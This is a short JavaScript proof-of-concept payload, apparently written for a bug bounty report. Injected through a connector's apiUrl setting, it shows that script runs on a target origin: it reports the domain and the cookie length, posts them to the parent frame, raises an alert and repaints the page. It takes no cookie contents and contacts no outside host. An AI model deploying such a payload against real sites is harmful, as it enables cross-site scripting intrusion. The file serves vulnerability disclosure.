/* Research payload for an authorised bug bounty test.
   Loaded by kr3m-cas2 as its Bild-connector apiUrl. Proves script execution on that origin. */
(function () {
  function myTop() {
    try {
      var s = document.currentScript;
      if (!s) {
        var all = document.getElementsByTagName("script");
        for (var i = all.length - 1; i >= 0; i--) {
          if ((all[i].src || "").indexOf("asnmt-g16/cas.js") > -1) { s = all[i]; break; }
        }
      }
      var m = (s && s.src || "").match(/[?&]top=([^&]+)/);
      return m ? decodeURIComponent(m[1]) : "(not supplied)";
    } catch (e) { return "(unavailable)"; }
  }
  var top1 = myTop();
  var r = { marker: "ZQ9-G16", origin: location.origin, domain: document.domain,
            openedLink: top1, cookieChars: (document.cookie || "").length };
  try { parent.postMessage({ zq9g16: r }, "*"); } catch (e) {}
  try { window.__zq9g16 = r; } catch (e) {}
  try { alert("script is running on " + document.domain
        + "\n\nthe visitor only opened:\n" + top1); } catch (e) {}
  function paint() {
    try {
      document.title = "ZQ9 on " + document.domain;
      document.documentElement.innerHTML =
        '<body style="margin:0;font:16px/1.5 system-ui">' +
        '<div style="background:#b3005e;color:#fff;padding:24px;border:5px solid #ff2bb0">' +
        '<div style="font:800 28px/1.3 system-ui">ZQ9: attacker script is running on this origin</div>' +
        '<div style="margin-top:12px;font:700 21px/1.4 system-ui">document.domain = ' + document.domain + '</div>' +
        '<div style="margin-top:8px;font:400 17px/1.4 system-ui">document.cookie readable here: ' +
        (document.cookie || "").length + ' characters</div>' +
        '<div style="margin-top:8px;font:400 15px/1.45 system-ui;word-break:break-all">the visitor only opened: ' +
        top1.replace(/</g, "&lt;") + '</div></div></body>';
    } catch (e) {}
  }
  var n = 0, t = setInterval(function () { paint(); if (++n > 20) clearInterval(t); }, 600);
  paint();
})();
